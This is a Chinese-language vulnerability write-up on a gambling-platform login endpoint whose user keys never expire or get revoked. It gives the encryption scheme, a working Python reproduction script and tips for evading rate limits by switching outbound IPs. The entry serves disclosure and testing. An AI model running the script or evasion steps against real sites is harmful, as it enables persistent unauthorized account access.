# WG-lobby 系白标盘 fastLogin：userkey 永久有效 + 每次调用再铸一枚（无轮换/无撤销）

## 0. 缺陷一句话
`POST /hall/api/member/fastLogin` 用**任一历史 userkey** 就能免密换会话，并且：
- 回包里 `data.userkey` 是**本次新铸的 342 字符 blob**（与传入的 key 不同）；
- 传入的老 userkey **不失效**，同一账号可同时持有任意多枚永久有效 userkey；
- 没有任何撤销入口，改登录口令也不影响既有 userkey。

即 userkey = 账号级永久免密票据，每登录一次就净增一枚。

## 1. 前置条件
1. `/hall/api` 前缀可达（CDN 落地域 / CloudFront / ELB 门面 / 裸源站均可）。
2. **必须直连**：Python `requests.Session().trust_env = False`；curl 加 `--noproxy '*'`。
   否则代理页/CF 挑战页会返回 200 HTML，是本类目标最常见的假阳性来源。
3. 公开 staticToken（平台级，不是用户凭据）：
   ```http
   GET /hall/api/gohal/getSysInfo?os_type=4
   siteCode: <租户号>
   currency: <币种>
   ```
   → `data.token`。也可从 `GET /hall/api/lobby/config/getSiteConfig.json` 或前端 JS 内联配置 grep。
4. 至少一枚该账号的历史 userkey（两种取法）：
   - `POST /hall/api/member/register` 成功回包的 `data.userkey`（见 kb `wg-lobby-plain-mode-phone-register-fastlogin-userkey-session`）；
   - 或之前任一次 `fastLogin` 回包里的 `data.userkey`。
5. 测试账号必须是自己铸的号，别拿真实用户 key 做实验。

## 2. 请求信封（chipher 通道）
```
k1  = md5( TOKEN + md5_hex(TOKEN) ).hexdigest()[2:18]   # 16 字符 → AES-128 key
IV  = b"5421698523412578"
alg = AES-128-CBC, 明文 JSON 用 \x00 补齐到 16 的倍数（ZeroPad），再 base64
```
请求头：
```
siteCode: <SITE_CODE>
currency: <CURRENCY>
x-data-mode: chipher
x-version: 9
platformType: 5
language: en
device: <uuid>
token: <公开 staticToken>
Content-Type: text/plain
```
DTO（实测字段）：
```json
{"domain":"<前端域名>","clientType":5,"jpush_id":"","loginId":"<uuid4>",
 "deviceHash":"<32hex>","os_type":4,"deviceOsType":4,"deviceModel":"Chrome 131",
 "platformType":"1001","operationId":0,"pkgId":1,"fromClub":2,
 "networkType":"UNKNOWN","token":"<公开 staticToken>","userkey":"<历史 userkey>"}
```

## 3. 三步判据（全部要有回显）
1. **基线**：用老 userkey 打 fastLogin
   → `HTTP 200`（约 3308B）`{"code":1,"data":{"username":<uid>,"session_key":"...","userkey":"<新 342 字符>","jwt_token":"eyJ..."}}`
   记下 session_key 与回吐的新 userkey。
2. **等价性**：把 body.userkey 换成上一步回吐的新 key（或换另一枚更早签发的 key）重放
   → 仍 `code=1`，`username` 与 `session_key` **逐字节相同**，`data.userkey` **又是一枚新值**。
3. **无撤销**：再换回最初的注册 userkey 重放
   → 仍 `code=1`、username/session_key 不变，又回吐第三枚新 key。
   三枚 blob 互不相同、旧 key 全部可用 → 结论成立。

判定要点：**不是看 code=1，而是看「每次回包的 data.userkey 都是新值且旧 key 依然可用」**。
`session_key` 相同说明是同一账号同一会话；userkey 只是不断被增发。

## 4. 最小复现脚本（脱敏）
```python
#!/usr/bin/env python3
# 用法: python3 fastlogin_userkey_probe.py https://<HOST> <siteCode> <currency> <TOKEN> <USERKEY>
import sys, json, base64, hashlib, time, uuid, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
requests.packages.urllib3.disable_warnings()

HOST, SC, CUR, TOK, UK = sys.argv[1:6]
IV = b"5421698523412578"
KEY = hashlib.md5((TOK + hashlib.md5(TOK.encode()).hexdigest()).encode()).hexdigest()[2:18]

S = requests.Session(); S.trust_env = False; S.verify = False   # 关键：不走系统代理

def enc(o):
    d = json.dumps(o, separators=(",", ":")).encode()
    d += b"\x00" * ((-len(d)) % 16)
    return base64.b64encode(AES.new(KEY.encode(), AES.MODE_CBC, IV).encrypt(d)).decode()

def dec(t):
    raw = base64.b64decode(t + "=" * ((4 - len(t) % 4) % 4))
    p = AES.new(KEY.encode(), AES.MODE_CBC, IV).decrypt(raw)
    try: return unpad(p, 16).decode()
    except Exception: return p.rstrip(b"\x00").decode("utf-8", "replace")

def fastlogin(uk):
    body = {"domain": "<FRONT_DOMAIN>", "clientType": 5, "loginId": str(uuid.uuid4()),
            "deviceHash": hashlib.md5(b"artex-device").hexdigest(), "os_type": 4,
            "deviceOsType": 4, "deviceModel": "Chrome 131", "platformType": "1001",
            "operationId": 0, "pkgId": 1, "fromClub": 2, "networkType": "UNKNOWN",
            "token": TOK, "userkey": uk}
    h = {"siteCode": SC, "currency": CUR, "x-data-mode": "chipher", "x-version": "9",
         "platformType": "5", "language": "en", "device": "<uuid>",
         "token": TOK, "Content-Type": "text/plain"}
    r = S.post(HOST + "/hall/api/member/fastLogin", headers=h, data=enc(body), timeout=30)
    txt = dec(r.text) if not r.text.lstrip().startswith("{") else r.text
    j = json.loads(txt[txt.find("{"):])
    d = j.get("data") or {}
    print(r.status_code, len(r.content), j.get("code"), d.get("username"),
          str(d.get("session_key"))[:16], "ret_uk_len=", len(d.get("userkey") or ""))
    return d

k0 = UK
k1 = (fastlogin(k0) or {}).get("userkey")      # 基线：老 key → 新 key
time.sleep(1.3)
k2 = (fastlogin(k1) or {}).get("userkey")      # 用新 key → 又铸一枚
time.sleep(1.3)
fastlogin(k0)                                   # 老 key 仍可用 → 无撤销
# 判据：三次都 code=1、username/session_key 一致、ret_uk_len=342 且 k0/k1/k2 互异
```

## 5. 失败/边界排查
| 现象 | 含义 |
|---|---|
| 200 但 body 是 HTML / 出现 Cloudflare 挑战 | 走了代理或没关 TLS 指纹，假阳性 |
| `code=2005/2006` | userkey 无效或不属于该 siteCode；先确认 key 长度 342 且是**该租户**铸的 |
| `code=9110`（同主机改 siteCode 头） | 该 userkey 绑定了租户，**不能跨站点复用**（这同时是危害边界） |
| `code=1` 但 `data.userkey` 为空/与传入相同 | 该租户已修复回吐逻辑，只能算「userkey 可换会话」的老问题 |
| 459/风控 | 频率过高，控制 ≥1.3s/发并换出口 |

## 6. 危害与边界
- **自我作用域**：只能拿到调用者自己账号的 userkey，不能凭此接管他人账号，故评级 low。
- **真实危害**：userkey 一旦外泄（前端 `_ti=base64(tokenInfos)` 分享参数、URL、设备缓存、日志、客服工单），
  泄露者可用它**永久**免密登录该账号，且受害者改登录口令、改提现密码都无法把它踢下线；
  同时每被使用一次就多一枚副本，泄露面只会扩大不会收敛。
- 与 kb `wg-lobby-plain-mode-phone-register-fastlogin-userkey-session`（注册+fastLogin 铸号链）
  及 `wg-lobby-hall-member-getfastlogin-statictoken-is-session-sha`（guest 会话）区别：
  本条只讲**凭据生命周期**缺陷，前置是已经持有 userkey，不涉及注册/验证码。